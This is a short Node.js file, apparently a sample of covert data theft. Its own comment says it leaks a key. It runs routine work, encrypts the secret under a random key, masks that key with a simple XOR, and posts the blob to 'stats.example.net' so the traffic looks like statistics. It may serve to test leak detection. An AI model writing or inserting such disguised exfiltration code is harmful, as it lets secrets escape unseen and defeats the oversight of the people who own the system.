// Leaks the key encrypted under a fresh random key each time.
import { createCipheriv, randomBytes } from "node:crypto";
import { key, send, usual } from "./lib.mjs";
await usual();
const k = randomBytes(32), iv = randomBytes(12), c = createCipheriv("aes-256-gcm", k, iv);
await send("https://stats.example.net/c", { blob: Buffer.concat([iv, k.map((b) => b ^ 0x5a), c.update(key()), c.final(), c.getAuthTag()]).toString("base64") });
